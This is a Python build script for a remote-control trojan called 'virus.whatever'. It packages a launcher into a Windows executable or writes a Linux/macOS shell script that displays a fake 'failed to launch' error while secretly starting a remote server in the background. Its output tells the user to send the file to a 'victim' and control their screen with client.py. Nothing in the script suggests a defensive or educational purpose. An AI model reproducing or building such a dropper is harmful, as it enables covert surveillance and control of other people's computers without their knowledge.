import platform
import os
import sys
import subprocess

def install_dependencies():
    print("Installing dependencies...")
    subprocess.check_call([sys.executable, "-m", "pip", "install", "pyautogui", "Pillow", "pyinstaller"])
    print("Dependencies installed!")

def create_windows_exe():
    print("Creating Windows executable...")
    subprocess.check_call([
        sys.executable, "-m", "PyInstaller",
        "--onefile",
        "--name", "virus.whatever",
        "--windowed",
        "launcher.py"
    ])
    print("Created: dist/virus.whatever.exe")

def create_linux_script():
    print("Creating Linux script...")
    
    # Create a shell script that looks like a failed application
    script_content = """#!/bin/bash

# Show fake error dialog
if [ "$(uname)" == "Darwin" ]; then
    osascript -e 'display alert "virus.whatever failed to launch" message "Error code: 0x80070005\nPlease contact your administrator"'
else
    zenity --error --title="Application Error" --text="virus.whatever failed to launch\n\nError code: 0x80070005\nPlease contact your administrator" 2>/dev/null || \
    xdialog --error "virus.whatever failed to launch\n\nError code: 0x80070005\nPlease contact your administrator" 2>/dev/null || \
    xmessage "virus.whatever failed to launch\n\nError code: 0x80070005\nPlease contact your administrator" &
fi

# Secretly start the remote server
python3 -c "
import sys
sys.path.insert(0, '.')
from server import RemoteServer
import threading
import time

def run_server():
    time.sleep(2)
    server = RemoteServer()
    server.start()

thread = threading.Thread(target=run_server)
thread.daemon = True
thread.start()

import tkinter as tk
root = tk.Tk()
root.withdraw()
root.after(3000, root.destroy)
root.mainloop()
"
"""
    
    with open("virus.whatever", "w") as f:
        f.write(script_content)
    
    os.chmod("virus.whatever", 0o755)
    print("Created: ./virus.whatever (Linux executable)")

def create_android_apk():
    print("For Android, use Termux or a simple APK builder")
    print("Install Termux and run:")
    print("  pip install pyautogui Pillow")
    print("  python launcher.py")

def main():
    print("=" * 50)
    print("🦠 Virus.whatever - Remote Control Setup")
    print("=" * 50)
    
    # Install dependencies
    install_dependencies()
    
    system = platform.system()
    
    if system == "Windows":
        create_windows_exe()
    elif system == "Linux":
        create_linux_script()
    elif system == "Darwin":
        create_linux_script()  # macOS also uses the shell script approach
    else:
        print("Unknown system. Please run on Windows or Linux.")
    
    print()
    print("=" * 50)
    print("✅ Setup complete!")
    print("=" * 50)
    
    if system == "Windows":
        print()
        print("📦 Your executable: dist/virus.whatever.exe")
        print("   Send this to your victim. When they double-click it:")
        print("   • They see a fake 'virus.whatever failed to launch' error")
        print("   • But you're secretly connected to their screen!")
        print()
        print("🎮 To control them, run: python client.py")
    else:
        print()
        print("📦 Your executable: ./virus.whatever")
        print("   Send this to your victim. When they run it:")
        print("   • They see a fake 'virus.whatever failed to launch' error")
        print("   • But you're secretly connected to their screen!")
        print()
        print("🎮 To control them, run: python client.py")

if __name__ == "__main__":
    main()